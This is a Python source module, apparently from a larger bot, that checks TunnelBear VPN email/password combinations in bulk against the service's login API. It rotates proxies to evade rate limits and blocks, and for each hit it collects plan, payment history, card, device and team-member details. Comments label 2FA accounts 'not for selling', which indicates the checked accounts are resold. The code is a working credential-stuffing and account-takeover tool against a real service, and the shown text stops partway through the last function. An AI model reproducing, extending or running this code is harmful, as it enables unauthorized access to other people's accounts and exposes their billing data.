"""TunnelBear checker (requests-only, no browser).

Route (current web app JS 2026-12-15 + dummy proof):
POST prod-api-dashboard.tunnelbear.com/dashboard/web/v2/token
JSON {username, password, grant_type:"password",
device:"browser-<uuid>"} -> 401 {error_code,error_id,
error_message} = wrong credentials (proven once with a
dummy via RESI_PROXY socks5h://127.0.0.1:18081 Render
egress; direct also reachable anonymously). 200 with
access_token, or mfa_type+login_token = 2FA (EMAIL/TOTP).
Then POST .../v2/tokenCookie (Bearer) sets the web session
cookie, and capture is read from core
prod-api-core.tunnelbear.com/core/web/api/getUserDetails
(bearType/paymentStatus/fullVersionUntil/dataLeft/dataCap/
channel/isDunning/teamRole), dashboard /v2/account
(nextDataReset), core /api/getBillingDetails and dashboard
/v2/get_mfa — probed defensively, missing hidden, never
invented. Plan mapping from the web JS: bearType containing
Giant -> Giant (monthly), Grizzly -> Grizzly (yearly),
else Free. Premium = Giant/Grizzly/paid plan active.
Proxy: TunnelBear exposes no manual proxy creds normally;
if account payloads ever expose proxy username/password/
hosts they are extracted and each host/port is tested
against an anonymous IP echo like purevpn.py.
Captcha (Turnstile) is never solved: a captcha verdict is
reported honestly, password NOT proven wrong.
Credentials via RESI_PROXY/CHECKER_PROXY only, never free
pool. Passwords/tokens never printed in chat/logs.
Full capture expanded 2026-12-15 (Mohamad "more cap"):
billing history (lastYearsPayments: count/total/detail/
first+last), team (core /team, /team/getBillingDetails,
/team/pending, /team/members — fetched only when teamRole
present: name/domain/member+pending counts, masked member
detail, billing contact masked, card, dunning/cancelled),
data used/percent, billing cycle + JS recurring derivation,
devices detail/platforms, security (password changed, last
login, recovery codes), account age/language/timezone.
Wired 2026-12-15 after live sample: 3 alive Free
(Little TunnelBear, paymentStatus FREE, dataLeft=dataCap),
2 wrong_password; network verdicts rotate owned egress
18081-18085. Free fullVersionUntil Jan 1 2000 is hidden;
createdDate = member_since; mfa_status disabled = no 2FA.
"""
from __future__ import annotations

import os
import re
import threading
import time
import uuid

import streamcheck as sc

SERVICE = "TunnelBear"
EMOJI = "🐻"
CMD = "tunnelbear"
TV_CMD = "tunnelbear"
BULK_CAP = 500
BULK_CONCURRENCY = 4  # egress pool, adaptive gate
GATE_START = 2
BULK_DELAY_S = 0.25
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
DASH = "https://prod-api-dashboard.tunnelbear.com/dashboard/web"
CORE = "https://prod-api-core.tunnelbear.com/core/web"
API = "https://api.tunnelbear.com"

parse_tunnelbear_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_tunnelbear_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())


def extract_tunnelbear_code(text):
    return None


def _proxies():
    """Owned Render egress forwarders 18081-18085, round-robin
    (watchit pattern): a network verdict on one egress retries
    the next instead of surfacing as retrying. TUNNELBEAR_PROXIES
    overrides. Credentials never via a free pool."""
    env = os.environ.get("TUNNELBEAR_PROXIES", "").strip()
    if env:
        return [x.strip() for x in env.split(",") if x.strip()]
    pool = ["socks5h://127.0.0.1:%d" % port
            for port in (18081, 18082, 18083, 18084, 18085)]
    pool.append(os.environ.get("RESI_PROXY"))
    return list(dict.fromkeys(x for x in pool if x))


_ROT = {"idx": 0, "bad_until": {}}
_ROT_LOCK = threading.Lock()
ROTATE_VERDICTS = ("network_timeout", "network_error",
                   "rate_limited", "bot_blocked")


def _next_proxy():
    pool = _proxies()
    if not pool:
        return None
    now = time.time()
    with _ROT_LOCK:
        for _ in range(len(pool)):
            cand = pool[_ROT["idx"] % len(pool)]
            _ROT["idx"] += 1
            if _ROT["bad_until"].get(cand, 0) <= now:
                return cand
        return min(pool, key=lambda x: _ROT["bad_until"].get(x, 0))


def _mark_bad(proxy):
    if proxy:
        with _ROT_LOCK:
            _ROT["bad_until"][proxy] = time.time() + 300


def _session(proxy=None):
    return sc.make_session(
        "https://prod-api-dashboard.tunnelbear.com",
        "https://www.tunnelbear.com/account/login",
        proxy=proxy if proxy is not None
        else os.environ.get("RESI_PROXY"))


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


_SENSITIVE = {"token", "accesstoken", "access_token",
              "refreshtoken", "refresh_token", "jwt",
              "login_token", "logintoken", "password",
              "proxypassword", "proxy_password",
              "email", "mail", "user", "phone", "address",
              "ip", "session", "secret", "apikey", "api_key",
              "recoverycodes", "recovery_codes", "txid",
              "transactionid", "cardnumber", "card_number",
              "billingcontact", "billing_contact"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 4:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            key = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, (dict, list)):
                _flatten(v, key, out, depth + 1)
            elif v not in (None, "", [], {}):
                out[key] = v
    elif isinstance(obj, list):
        for i, v in enumerate(obj[:20]):
            _flatten(v, "%s[%d]" % (prefix, i), out, depth + 1)
    return out


def _extra_fields(*bodies):
    flat = {}
    for b in bodies:
        if isinstance(b, dict):
            flat.update(_flatten(b))
    extra = {}
    for k in sorted(flat):
        leaf = k.rsplit(".", 1)[-1].split("[")[0].lower()
        if leaf in _SENSITIVE or leaf in _NAMED_LEAVES:
            continue  # already captured as named rows
        v = flat[k]
        if isinstance(v, str):
            if len(v) > 90:
                continue
            v = re.sub(r"[\w.+-]+@[\w-]+\.[\w.-]+",
                       lambda m: sc.mask_email(m.group(0)) or "***",
                       v)
        extra[k] = v
        if len(extra) >= 80:
            break
    return extra or None


def _deep(obj, keys):
    return sc.deep(obj, keys)


def _first(bodies, keys):
    for b in bodies:
        v = _deep(b, keys)
        if v not in (None, "", [], {}):
            return v
    return None


def _truthy(v):
    return v is True or str(v).lower() in (
        "true", "yes", "enabled", "1", "on")


def _proxy_info(bodies):
    """Extract proxy creds/hosts from account payloads."""
    user = _first(bodies, ("proxyUsername", "proxy_username",
                           "proxyUser", "vpnUsername",
                           "vpn_username"))
    pw = _first(bodies, ("proxyPassword", "proxy_password",
                         "vpnPassword", "vpn_password"))
    hosts = []
    flat = {}
    for b in bodies:
        if isinstance(b, dict):
            flat.update(_flatten(b))
    for k, v in flat.items():
        lk = k.lower()
        if isinstance(v, str) and ("proxy" in lk or
                                   "server" in lk or
                                   "host" in lk):
            for h in re.findall(
                    r"[a-z0-9.-]+\.(?:tunnelbear\.com|"
                    r"polargrizzly\.com)", v.lower()):
                if h.split(".")[0] in ("api", "www", "help",
                                       "prod-api-core",
                                       "prod-api-dashboard",
                                       "prod-api-payment"):
                    continue
                if h not in hosts:
                    hosts.append(h)
    return user, pw, hosts[:12]


def test_proxy(user, pw, hosts):
    """Try each host/port vs anonymous echo; (ok, host,
    port, note). Never prints pw."""
    if not (user and pw and hosts):
        return None, None, None, None
    import requests as _rq
    for host in hosts:
        for port in (80, 8080, 3128, 443, 8000):
            proxy = "http://%s:%s@%s:%d" % (user, pw, host, port)
            try:
                r = _rq.get("http://api.ipify.org?format=json",
                            proxies={"http": proxy,
                                     "https": proxy},
                            timeout=8)
                if r.status_code == 200 and r.text.strip():
                    return True, host, port, "echo ok"
            except Exception:
                continue
    return False, None, None, None


def _plan_from_bear(bear_type, raw_plan, payment_status):
    """Web JS: Giant->giant, Grizzly->grizzly, else free."""
    bear = str(bear_type or "")
    if "Giant" in bear:
        return "Giant"
    if "Grizzly" in bear:
        return "Grizzly"
    if "Kodiak" in bear:
        return "Kodiak"
    if raw_plan:
        return str(raw_plan)
    ps = str(payment_status or "").upper()
    if ps.startswith("PAID"):
        return "Unlimited"
    if bear or ps == "FREE":
        return "Free"
    return None


def _data_label(value):
    """dataLeft/dataCap are bytes (web JS: /1024/1024 = MB)."""
    if value in (None, ""):
        return None
    try:
        n = float(value)
    except (TypeError, ValueError):
        return str(value)
    if n >= 1024 ** 3:
        return "%.2f GB" % (n / 1024 ** 3)
    if n >= 1024 ** 2:
        return "%.0f MB" % (n / 1024 ** 2)
    if n > 0:
        return "%.0f B" % n
    return "0 MB"


def _clean_date(raw):
    d = sc.fmt_date(raw) if raw else None
    return None if d and d <= "2000-01-02" else d


_NAMED_LEAVES = {
    "beartype", "paymentstatus", "dataleft", "datacap",
    "createddate", "fullversionuntil", "mfa_status",
    "isdunning", "yearlypurchase", "enabled", "teamrole",
    "nextdatareset", "channel", "activegotb", "lastyearsPayments".lower(),
    "members", "pages", "membercount", "dunningstate",
    "cancelled", "card", "domain", "name", "emailverified",
    "country", "price", "currency", "amount", "date",
    "product", "paymentmethod", "role", "devices",
    "sessions", "lastlogin", "passwordchanged",
}


def _mask(v):
    if isinstance(v, str) and "@" in v:
        return sc.mask_email(v)
    return v


def _payments(bodies):
    """billingData.lastYearsPayments[] {date,paymentMethod,
    product,amount,txId} — txId never captured."""
    rows = _first(bodies, ("lastYearsPayments", "payments",
                           "paymentHistory", "transactions",
                           "invoices"))
    if not isinstance(rows, list):
        return {}
    clean = []
    for r in rows[:50]:
        if not isinstance(r, dict):
            continue
        amt = r.get("amount", r.get("total", r.get("price")))
        try:
            amt_f = float(amt) if amt is not None else None
        except (TypeError, ValueError):
            amt_f = None
        clean.append({
            "date": sc.fmt_date(r.get("date") or
                                r.get("createdAt") or
                                r.get("paidAt")),
            "method": r.get("paymentMethod") or r.get("method"),
            "product": r.get("product") or r.get("description"),
            "amount": amt_f,
            "currency": r.get("currency") or "USD",
        })
    if not clean:
        return {"payments_count": 0} if rows == [] else {}
    total = sum(c["amount"] for c in clean
                if c["amount"] is not None)
    detail = "; ".join(
        "%s %s %s %s" % (c["date"] or "?", c["method"] or "?",
                         c["product"] or "?",
                         ("%.2f" % c["amount"])
                         if c["amount"] is not None else "?")
        for c in clean[:12])
    dated = [c for c in clean if c["date"]]
    out = {"payments_count": len(clean),
           "payments_total": ("%.2f USD" % total) if total else None,
           "payments_detail": detail or None}
    if dated:
        first = min(dated, key=lambda c: c["date"])
        last = max(dated, key=lambda c: c["date"])
        out["first_payment_date"] = first["date"]
        out["last_payment_date"] = last["date"]
        out["last_payment_amount"] = (
            "%.2f %s" % (last["amount"], last["currency"])
            if last["amount"] is not None else None)
        out["last_payment_method"] = last["method"]
        out["last_payment_product"] = last["product"]
    return out


def _team(bodies):
    """Team payloads: /team {name,memberCount,dunningState,
    cancelled,card,billingContact,domain{domain}}, /pending
    [invites], /members {members[{email,role}],pages},
    /team/getBillingDetails [payments]. Emails masked."""
    out = {}
    team_name = _first(bodies, ("teamName", "team_name"))
    if not team_name:
        for b in bodies:
            if isinstance(b, dict) and b.get("name") and \
                    any(k in b for k in ("memberCount",
                                         "dunningState",
                                         "billingContact")):
                team_name = b["name"]
                break
    member_count = _first(bodies, ("memberCount",
                                   "membersCount", "seatCount",
                                   "seats", "teamSize"))
    dunning_state = _first(bodies, ("dunningState",
                                    "dunning_state"))
    billing_contact = _first(bodies, ("billingContact",
                                      "billing_contact"))
    domain_obj = _first(bodies, ("domain",))
    domain = None
    if isinstance(domain_obj, dict):
        domain = domain_obj.get("domain") or domain_obj.get("name")
        out["team_domain_signup"] = _first(
            [domain_obj], ("enabled", "active", "verified",
                           "domainSignup"))
    elif isinstance(domain_obj, str) and "." in domain_obj:
        domain = domain_obj
    members = _first(bodies, ("members",))
    pending = None
    for b in bodies:
        if isinstance(b, list) and b and isinstance(b[0], dict) \
                and ("email" in b[0] or "role" in b[0]):
            pending = b
    # pending may arrive wrapped
    pend_wrapped = _first(bodies, ("pending", "pendingInvites",
                                   "invites", "pendingMembers"))
    if isinstance(pend_wrapped, list):
        pending = pend_wrapped
    if isinstance(members, list) and members:
        detail = []
        admins = 0
        for m in members[:30]:
            if isinstance(m, dict):
                em = _mask(m.get("email") or m.get("user") or "?")
                role = m.get("role") or m.get("teamRole") or ""
                if str(role).upper() == "ADMIN":
                    admins += 1
                detail.append("%s (%s)" % (em, role) if role
                              else str(em))
            elif isinstance(m, str):
                detail.append(str(_mask(m)))
        out["team_members_detail"] = ", ".join(detail) or None
        out["team_admins_count"] = admins or None
        if member_count is None:
            member_count = len(members)
    if isinstance(pending, list):
        out["team_pending_count"] = len(pending)
        det = []
        for m in pending[:20]:
            if isinstance(m, dict):
                det.append(str(_mask(m.get("email") or "?")))
            elif isinstance(m, str):
                det.append(str(_mask(m)))
        out["team_pending_detail"] = ", ".join(det) or None
    out.update({
        "team_name": team_name,
        "team_member_count": member_count,
        "team_dunning_state": dunning_state,
        "team_cancelled": _first(bodies, ("cancelled",
                                          "teamCancelled")),
        "team_card": _first(bodies, ("card", "teamCard")),
        "team_billing_contact": _mask(billing_contact),
        "team_domain": domain,
        "team_expiry": _clean_date(_first(
            bodies, ("teamExpiry", "teamRenewalDate",
                     "renewalDate"))),
    })
    return {k: v for k, v in out.items()
            if v not in (None, "", [], {})}


def _devices(bodies):
    rows = _first(bodies, ("devices", "sessions",
                           "connectedDevices", "deviceList"))
    if not isinstance(rows, list) or not rows:
        return {}
    detail, platforms = [], []
    for d in rows[:20]:
        if isinstance(d, dict):
            name = (d.get("name") or d.get("deviceName") or
                    d.get("platform") or d.get("type") or
                    d.get("os") or "?")
            plat = d.get("platform") or d.get("os") or d.get("type")
            if plat and str(plat) not in platforms:
                platforms.append(str(plat))
            last = sc.fmt_date(d.get("lastSeen") or
                               d.get("lastActive") or
                               d.get("lastLogin"))
            detail.append("%s%s" % (name, " (%s)" % last
                                    if last else ""))
        elif isinstance(d, str):
            detail.append(d)
    return {"devices_detail": ", ".join(detail) or None,
            "device_platforms": ", ".join(platforms) or None}


def build_capture(email, bodies, live_check=None,
                  proxy_test=True):
    bodies = [b for b in bodies
              if isinstance(b, (dict, list))]
    bear_type = _first(bodies, ("bearType", "bear_type"))
    payment_status = _first(bodies, ("paymentStatus",
                                     "payment_status"))
    raw_plan = _first(bodies, ("planName", "plan_name",
                               "subscriptionPlan",
                               "productName"))
    # A bare "plan" may be the JS-derived giant/grizzly/free.
    if not raw_plan:
        p = _first(bodies, ("plan",))
        if p and str(p).lower() in ("giant", "grizzly",
                                    "kodiak", "free",
                                    "unlimited", "teams"):
            raw_plan = str(p).title()
    plan = _plan_from_bear(bear_type, raw_plan, payment_status)
    status = _first(bodies, ("subscriptionStatus",
                             "subscription_status",
                             "accountStatus", "status"))
    expiry_raw = _first(bodies, ("fullVersionUntil",
                                 "expiryDate", "expiry_date",
                                 "expirationDate", "expiresAt",
                                 "validUntil", "endDate",
                                 "subscriptionExpiry"))
    expiry = sc.fmt_date(expiry_raw) if expiry_raw else None
    if expiry and expiry <= "2000-01-02":
        # Free accounts carry fullVersionUntil Jan 1 2000 (and
        # epoch variants) = no paid expiry; never show it, and
        # never let it mark a Free account expired.
        expiry = None
    days = sc.days_left(expiry) if expiry else None
    plan_l = str(plan or "").lower()
    ps_u = str(payment_status or "").upper()
    status_l = str(status or "").lower()
    is_dunning = _truthy(_first(bodies, ("isDunning",
                                         "is_dunning",
                                         "dunning")))
    on_hold = True if (is_dunning or any(
        w in status_l for w in ("hold", "grace", "paused",
                                "past_due",
                                "payment_failed"))) else None
    was_paid = plan_l in ("giant", "grizzly", "kodiak",
                          "unlimited", "teams") or \
        ps_u.startswith("PAID")
    expired = True if (any(w in status_l for w in
                           ("expired", "cancelled",
                            "canceled", "ended", "lapsed"))
                       or (was_paid and days is not None
                           and days < 0)) else None
    active = was_paid and not expired and \
        (days is None or days >= 0)
    if plan_l == "free" or ps_u == "FREE":
        is_premium = False
    elif was_paid:
        is_premium = True
    elif status or plan or bear_type:
        is_premium = False
    else:
        is_premium = None
    # 2FA / MFA (EMAIL or TOTP in the web app)
    mfa_type = _first(bodies, ("mfa_type", "mfaType",
                               "twoFactorType"))
    # Live shape: get_mfa -> {mfa_status: "disabled",
    # enabled: False}. disabled/False = NO 2FA (twofa None),
    # enabled/True = 2FA. A bare mfa dict must not read as on.
    mfa_status = _first(bodies, ("mfa_status", "mfaStatus"))
    mfa_obj = _first(bodies, ("mfa", "get_mfa", "getMfa"))
    if mfa_status is None and isinstance(mfa_obj, dict):
        mfa_status = mfa_obj.get("mfa_status") or \
            mfa_obj.get("status")
        if mfa_status is None and "enabled" in mfa_obj:
            mfa_status = ("enabled" if mfa_obj["enabled"]
                          else "disabled")
    if mfa_status is not None and not isinstance(mfa_status, str):
        mfa_status = "enabled" if _truthy(mfa_status) else "disabled"
    twofa_raw = _first(bodies, ("twoFactorEnabled",
                                "two_factor_enabled", "twofa",
                                "mfaEnabled", "mfa_enabled",
                                "twoFactor"))
    if str(mfa_status or "").lower() in ("disabled", "off",
                                         "false", "none"):
        twofa = None
    elif str(mfa_status or "").lower() in ("enabled", "on",
                                           "true"):
        twofa = True
    else:
        twofa = True if (mfa_type or _truthy(twofa_raw)) else None
    # Problem: banned/suspended/disabled/locked/unverified
    problem = None
    for key in ("banned", "suspended", "disabled", "locked",
                "accountLocked", "isBanned", "isSuspended"):
        if _truthy(_first(bodies, (key,))):
            problem = True
            break
    if any(w in status_l for w in ("banned", "suspended",
                                   "disabled", "locked",
                                   "terminated", "restricted")):
        problem = True
    email_verified = _first(bodies, ("emailVerified",
                                     "verified", "isVerified",
                                     "confirmed", "isConfirmed",
                                     "emailConfirmed"))
    if email_verified is False:
        problem = True
    # Data allowance
    data_left = _first(bodies, ("dataLeft", "data_left",
                                "remainingData", "dataRemaining"))
    data_cap = _first(bodies, ("dataCap", "data_cap",
                               "dataAllowance", "allowance"))
    data_pct = None
    try:
        if data_left is not None and data_cap:
            data_pct = "%d%%" % round(
                float(data_left) / float(data_cap) * 100)
    except (TypeError, ValueError, ZeroDivisionError):
        data_pct = None
    channel = _first(bodies, ("channel", "billingChannel",
                              "paymentChannel", "store"))
    card_on_file = True if str(channel or "").upper() == \
        "STRIPE" else _first(bodies, ("cardOnFile",
                                      "card_on_file"))
    devices = _first(bodies, ("devices", "sessions",
                              "connectedDevices"))
    devices_count = _first(bodies, ("devicesCount",
                                    "deviceCount", "maxDevices",
                                    "deviceLimit",
                                    "simultaneousConnections"))
    if devices_count is None and isinstance(devices, list):
        devices_count = len(devices)
    country_raw = _first(bodies, ("country", "countryCode",
                                  "country_code",
                                  "billingCountry"))
    # Billing cycle + recurring (web JS derivation)
    yearly_purchase = _first(bodies, ("yearlyPurchase",
                                      "yearly_purchase"))
    active_gotb = _truthy(_first(bodies, ("activeGOTB",
                                          "active_gotb")))
    if "MONTHLY" in ps_u:
        billing_cycle = "Monthly"
    elif "YEARLY" in ps_u or "ANNUAL" in ps_u:
        billing_cycle = "Yearly"
    elif str(yearly_purchase) == "1":
        billing_cycle = "Yearly"
    elif plan_l == "giant":
        billing_cycle = "Monthly"
    elif plan_l in ("grizzly", "kodiak"):
        billing_cycle = "Yearly" if plan_l == "grizzly" \
            else "2 Years"
    else:
        billing_cycle = None
    auto_renew_raw = _first(bodies, ("autoRenew", "auto_renew",
                                     "isAutoRenew", "recurring"))
    if auto_renew_raw is not None:
        auto_renew = _truthy(auto_renew_raw)
    elif active_gotb or is_dunning or \
            (plan_l == "grizzly" and str(yearly_purchase) == "0"):
        auto_renew = False if was_paid else None
    elif ps_u and ps_u not in ("FREE", "PAID_YEARLY"):
        auto_renew = True
    elif ps_u == "PAID_YEARLY":
        auto_renew = False
    else:
        auto_renew = None
    # Data used
    data_used = data_pct_used = None
    try:
        if data_left is not None and data_cap:
            used = float(data_cap) - float(data_left)
            if used >= 0:
                data_used = _data_label(used)
                data_pct_used = "%d%%" % round(
                    used / float(data_cap) * 100)
    except (TypeError, ValueError, ZeroDivisionError):
        pass
    member_since = sc.fmt_date(_first(
        bodies, ("createdDate", "createdAt", "memberSince",
                 "registrationDate", "joinDate", "created",
                 "signupDate")))
    account_age_days = None
    if member_since:
        try:
            from datetime import date as _date
            y, m, d = (int(x) for x in member_since[:10].split("-"))
            account_age_days = (_date.today() -
                                _date(y, m, d)).days
        except Exception:
            account_age_days = None
    payments = _payments(bodies)
    team = _team(bodies)
    device_info = _devices(bodies)
    p_user, p_pw, p_hosts = _proxy_info(bodies)
    p_ok = p_host = p_port = p_note = None
    if proxy_test and p_user and p_pw and p_hosts:
        p_ok, p_host, p_port, p_note = test_proxy(
            p_user, p_pw, p_hosts)
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": plan,
        "bear_type": bear_type,
        "payment_status": payment_status,
        "subscription_status": status,
        "is_premium": is_premium,
        "plan_active": True if active else (
            False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "next_payment_date": _clean_date(_first(
            bodies, ("nextBillingDate", "nextPaymentDate",
                     "renewalDate", "nextChargeDate"))),
        "days_left": days,
        "auto_renew": auto_renew,
        "billing_cycle": billing_cycle,
        "cancelled": _first(bodies, ("cancelled", "canceled",
                                     "isCancelled",
                                     "subscriptionCancelled")),
        "cancel_date": _clean_date(_first(
            bodies, ("cancelDate", "cancelledAt",
                     "cancellationDate"))),
        "purchase_date": _clean_date(_first(
            bodies, ("purchaseDate", "purchasedAt",
                     "subscriptionStart", "startDate",
                     "subscribedAt"))),
        "renewal_price": _first(bodies, ("renewalPrice",
                                         "nextChargeAmount",
                                         "regularPrice")),
        "discount": _first(bodies, ("discount", "coupon",
                                    "couponCode", "promoCode")),
        "active_gotb": True if active_gotb else None,
        "on_hold": on_hold,
        "is_dunning": True if is_dunning else None,
        "expired": expired,
        "twofa": twofa,
        "mfa_type": str(mfa_type).upper() if mfa_type else None,
        "mfa_status": mfa_status,
        "yearly_purchase": yearly_purchase,
        "problem": problem,
        "trial": _first(bodies, ("isTrial", "trial",
                                 "inTrial", "activeGOTB")),
        "data_left": _data_label(data_left),
        "data_cap": _data_label(data_cap),
        "data_percent_left": data_pct,
        "next_data_reset": sc.fmt_date(_first(
            bodies, ("nextDataReset", "dataResetDate",
                     "nextReset"))),
        "mobile_only": ("iOS" if bear_type and
                        "iOS" in str(bear_type) else
                        "Android" if bear_type and
                        "Android" in str(bear_type) else None),
        "team_role": _first(bodies, ("teamRole", "team_role")),
        "price": _first(bodies, ("price", "amount",
                                 "planPrice", "billingAmount")),
        "currency": _first(bodies, ("currency",
                                    "currencyCode")),
        "payment_method": _first(bodies, ("paymentMethod",
                                          "payment_method",
                                          "paymentType")),
        "payment_channel": channel,
        "card_on_file": card_on_file,
        "card_brand": _first(bodies, ("cardBrand", "brand",
                                      "cardType")),
        "card_last4": _first(bodies, ("last4", "cardLast4",
                                      "lastFour")),
        "data_used": data_used,
        "data_percent_used": data_pct_used,
        "unlimited_data": True if is_premium else None,
        "team_name": team.get("team_name"),
        "team_id": _first(bodies, ("teamId", "team_id")),
        "team_member_count": team.get("team_member_count"),
        "team_admins_count": team.get("team_admins_count"),
        "team_members_detail": team.get("team_members_detail"),
        "team_pending_count": team.get("team_pending_count"),
        "team_pending_detail": team.get("team_pending_detail"),
        "team_domain": team.get("team_domain"),
        "team_domain_signup": team.get("team_domain_signup"),
        "team_billing_contact": team.get("team_billing_contact"),
        "team_card": team.get("team_card"),
        "team_dunning_state": team.get("team_dunning_state"),
        "team_cancelled": team.get("team_cancelled"),
        "team_expiry": team.get("team_expiry"),
        "payments_count": payments.get("payments_count"),
        "payments_total": payments.get("payments_total"),
        "payments_detail": payments.get("payments_detail"),
        "first_payment_date": payments.get("first_payment_date"),
        "last_payment_date": payments.get("last_payment_date"),
        "last_payment_amount": payments.get("last_payment_amount"),
        "last_payment_method": payments.get("last_payment_method"),
        "last_payment_product": payments.get("last_payment_product"),
        "card_expiry": _first(bodies, ("cardExpiry",
                                       "card_expiry",
                                       "expiryMonth")),
        "billing_country": sc.country_label(_first(
            bodies, ("billingCountry", "billing_country")))
        if _first(bodies, ("billingCountry",
                           "billing_country")) else None,
        "devices_count": devices_count,
        "device_limit": _first(bodies, ("deviceLimit",
                                        "maxDevices",
                                        "simultaneousConnections")),
        "devices_detail": device_info.get("devices_detail"),
        "device_platforms": device_info.get("device_platforms"),
        "password_changed": _clean_date(_first(
            bodies, ("passwordChanged", "password_changed",
                     "passwordChangedAt"))),
        "last_login": _clean_date(_first(
            bodies, ("lastLogin", "last_login", "lastSeen",
                     "lastActive"))),
        "recovery_codes": _first(bodies, ("recoveryCodesCount",
                                          "backupCodesCount",
                                          "hasRecoveryCodes")),
        "language": _first(bodies, ("language", "locale",
                                    "lang")),
        "timezone": _first(bodies, ("timezone", "timeZone",
                                    "tz")),
        "referral_code": _first(bodies, ("referralCode",
                                         "referral_code",
                                         "inviteCode")),
        "account_age_days": account_age_days,
        "proxy_username": p_user,
        "proxy_password": p_pw,
        "proxy_hosts": ", ".join(p_hosts) or None,
        "proxy_count": len(p_hosts) or None,
        "proxy_list": p_hosts or None,
        "proxy_working": p_ok,
        "proxy_host": p_host,
        "proxy_port": p_port,
        "username": _first(bodies, ("username", "name",
                                    "fullName", "displayName")),
        "email_masked": sc.mask_email(email),
        "email_verified": email_verified,
        "country": sc.country_label(country_raw)
        if country_raw else None,
        "member_since": member_since,
        "account_id": _first(bodies, ("userId", "user_id",
                                      "accountId", "id")),
        "extra_fields": _extra_fields(*bodies),
        "login_route": "dashboard /v2/token mail:pass",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}


_CAPTURE_PATHS = (
    ("get", CORE + "/api/getUserDetails"),
    ("get", DASH + "/v2/account"),
    ("get", CORE + "/api/getBillingDetails"),
    ("get", DASH + "/v2/get_mfa"),
)


def _check_once(email, password, session=None):
    s = session or _session()
    try:
        resp = sc.request(
            s, "post", DASH + "/v2/token",
            json={"username": email, "password": password,
                  "grant_type": "password",
                  "device": "browser-" + str(uuid.uuid4())},
            headers={"Content-Type": "application/json"},
            timeout=15)
    except Exception as exc:
        name = type(exc).__name__.lower()
        verdict = ("network_timeout" if "timeout" in name
                   else "network_error")
        return _fail(verdict,
                     "TunnelBear login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    body = sc.resp_json(resp)
    err_text = " ".join(str(body.get(k) or "") for k in
                        ("error_code", "error_message",
                         "error", "message", "code")).lower()
    if status == 429:
        return _fail("rate_limited",
                     "TunnelBear rate-limited login (429).",
                     email)
    if "captcha" in err_text or "turnstile" in err_text or \
            "captcha" in text.lower():
        return _fail("captcha",
                     "TunnelBear asked for a captcha — "
                     "password NOT proven wrong.", email)
    if status in (401, 403):
        # Web UI: 401/403 = email/password combo not found,
        # unless the body says bot/block (classify first).
        cls = sc.classify_error(SERVICE, status, text)
        if cls and cls[0] in ("bot_blocked", "captcha",
                              "rate_limited"):
            return _fail(cls[0], cls[1], email)
        return _fail("wrong_password",
                     "TunnelBear email/password doesn't match.",
                     email)
    if status not in (200, 201):
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "TunnelBear login HTTP %s." % status, email)
    if body.get("mfa_type") or body.get("login_token"):
        cap = build_capture(
            email, [body],
            live_check="login ok; MFA required",
            proxy_test=False)
        cap["twofa"] = True
        if body.get("mfa_type"):
            cap["mfa_type"] = str(body["mfa_type"]).upper()
        return {"alive": True, "verdict": "twofa",
                "detail": "TunnelBear 2FA enabled (%s) — "
                          "not for selling."
                          % cap.get("mfa_type", "MFA"),
                "email": email, "capture": cap, "token": None}
    token = body.get("access_token") or _first(
        [body], ("accessToken", "token", "jwt"))
    if not token:
        return _fail("login_rejected",
                     "TunnelBear login ok but no access "
                     "token returned.", email)
    bodies = [body]
    notes = ["login ok"]
    headers = {"Authorization": "Bearer %s" % token}
    # Web session cookie for the core (getUserDetails) calls.
    try:
        r = sc.request(s, "post", DASH + "/v2/tokenCookie",
                       json={}, headers=headers, timeout=10)
        if r.status_code in (200, 201, 204):
            notes.append("tokenCookie ok")
    except Exception:
        pass
    for method, url in _CAPTURE_PATHS:
        try:
            r = sc.request(s, method, url, headers=headers,
                           timeout=10)
            if r.status_code == 200:
                b = sc.resp_json(r)
                if b:
                    bodies.append(b)
                    notes.append(url.rsplit("/", 1)[-1] + " ok")
        except Exception:
            continue
    # Team accounts only (teamRole in user details): team,
    # team billing, pending invites, members (web JS routes).
    if _first(bodies, ("teamRole", "team_role")):
        for url in (CORE + "/team",
                    CORE + "/team/getBillingDetails",
                    CORE + "/team/pending",
                    CORE + "/team/members?page=1"):
            try:
                r = sc.request(s, "get", url, headers=headers,
                               timeout=10)
                if r.status_code == 200:
                    b = sc.resp_json(r)
                    if not b:
                        try:
                            raw = r.json()
                        except Exception:
                            raw = None
                        if isinstance(raw, list) and raw:
                            b = raw
                    if b:
                        bodies.append(b)
                        notes.append(
                            url.rsplit("/", 1)[-1].split("?")[0]
                            + " ok")
            except Exception:
                continue
    cap = build_capture(email, bodies,
                        live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "TunnelBear 2FA enabled — "
                          "not for selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "TunnelBear account problem "
                          "(banned/locked/unverified).",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "TunnelBear login ok.", "email": email,
            "capture": cap, "token": None}


def check_tunnelbear_account(email, password, session=None):
    """Egress-rotating: a network/rate verdict marks that owned
    egress bad 5 min and retries the next (one try per pool
    egress); a real verdict returns at once. Only an exhausted
    pool surfaces infra for the bot's end-of-batch retry."""
    if session is not None:  # caller/test session: as-is
        return _check_once(email, password, session)
    pool = _proxies() or [None]
    last = None
    for _ in range(len(pool)):
        proxy = _next_proxy()
